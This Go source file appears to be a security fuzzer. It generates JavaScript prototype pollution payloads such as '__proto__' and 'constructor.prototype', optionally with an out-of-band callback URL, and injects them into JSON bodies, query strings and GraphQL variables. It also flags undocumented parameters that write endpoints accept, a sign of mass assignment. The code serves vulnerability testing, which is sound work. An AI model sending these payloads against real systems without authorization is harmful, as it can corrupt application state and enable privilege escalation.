// Package fuzz detects JavaScript prototype pollution and mass assignment. It
// injects __proto__ / constructor.prototype payloads into JSON bodies, URL
// parameters and query keys, and compares documented API parameters against the
// set a write endpoint actually accepts. Works for REST and GraphQL inputs.
package fuzz

import (
	"encoding/json"
	"net/url"
	"strings"
)

// Payload is one pollution key/value pair.
type Payload struct {
	Name  string `json:"name"`
	Value any    `json:"value"`
}

// PrototypePollutionPayloads returns the standard keys. The value is either a
// marker object or, when callback is non-empty, an OOB URL.
func PrototypePollutionPayloads(callback string) []Payload {
	val := any(map[string]any{"polluted": true})
	if callback != "" {
		val = callback
	}
	return []Payload{
		{Name: "__proto__", Value: val},
		{Name: "constructor", Value: map[string]any{"prototype": val}},
		{Name: "constructor.prototype", Value: val},
		{Name: "__proto__[polluted]", Value: "true"},
		{Name: "__proto__.polluted", Value: "true"},
	}
}

// InjectJSON returns one mutated body per payload. It injects into the top-level
// object and recursively into every nested object.
func InjectJSON(body []byte, callback string) [][]byte {
	var doc map[string]any
	if err := json.Unmarshal(body, &doc); err != nil {
		return nil
	}
	var out [][]byte
	for _, p := range PrototypePollutionPayloads(callback) {
		clone, _ := deepCopy(doc)
		injectRecursive(clone, p)
		b, err := json.Marshal(clone)
		if err == nil {
			out = append(out, b)
		}
	}
	return out
}

func injectRecursive(m map[string]any, p Payload) {
	for _, v := range m {
		switch child := v.(type) {
		case map[string]any:
			injectRecursive(child, p)
		case []any:
			for _, item := range child {
				if cm, ok := item.(map[string]any); ok {
					injectRecursive(cm, p)
				}
			}
		}
	}
	// Set after traversal so the injected value itself is never recursed into.
	m[p.Name] = p.Value
}

func deepCopy(in map[string]any) (map[string]any, error) {
	b, err := json.Marshal(in)
	if err != nil {
		return nil, err
	}
	var out map[string]any
	if err := json.Unmarshal(b, &out); err != nil {
		return nil, err
	}
	return out, nil
}

// InjectQuery returns one mutated URL per payload, adding the payload as a query
// key.
func InjectQuery(raw string, callback string) []*url.URL {
	u, err := url.Parse(raw)
	if err != nil {
		return nil
	}
	var out []*url.URL
	for _, p := range PrototypePollutionPayloads(callback) {
		cp := *u
		q := cp.Query()
		q.Set(p.Name, valueString(p.Value))
		cp.RawQuery = q.Encode()
		out = append(out, &cp)
	}
	return out
}

// InjectGraphQL adds the payloads to a GraphQL variables object.
func InjectGraphQL(vars map[string]any, callback string) []map[string]any {
	var out []map[string]any
	for _, p := range PrototypePollutionPayloads(callback) {
		cp, _ := deepCopy(vars)
		if cp == nil {
			cp = map[string]any{}
		}
		injectRecursive(cp, p)
		out = append(out, cp)
	}
	return out
}

func valueString(v any) string {
	switch x := v.(type) {
	case string:
		return x
	case bool:
		if x {
			return "true"
		}
		return "false"
	default:
		b, _ := json.Marshal(x)
		return string(b)
	}
}

// MassAssignment compares documented parameters with the parameters a write
// endpoint accepted.
type MassAssignment struct {
	Documented []string
}

// Undocumented returns accepted parameters that were not documented.
func (m MassAssignment) Undocumented(accepted []string) []string {
	doc := map[string]bool{}
	for _, d := range m.Documented {
		doc[strings.ToLower(strings.TrimSpace(d))] = true
	}
	var out []string
	for _, a := range accepted {
		if !doc[strings.ToLower(strings.TrimSpace(a))] {
			out = append(out, a)
		}
	}
	return out
}

// DiffParams returns the symmetric difference between documented and actual.
func DiffParams(documented, actual []string) (undocumented, missing []string) {
	doc := map[string]bool{}
	for _, d := range documented {
		doc[strings.ToLower(d)] = true
	}
	act := map[string]bool{}
	for _, a := range actual {
		act[strings.ToLower(a)] = true
	}
	for _, a := range actual {
		if !doc[strings.ToLower(a)] {
			undocumented = append(undocumented, a)
		}
	}
	for _, d := range documented {
		if !act[strings.ToLower(d)] {
			missing = append(missing, d)
		}
	}
	return
}
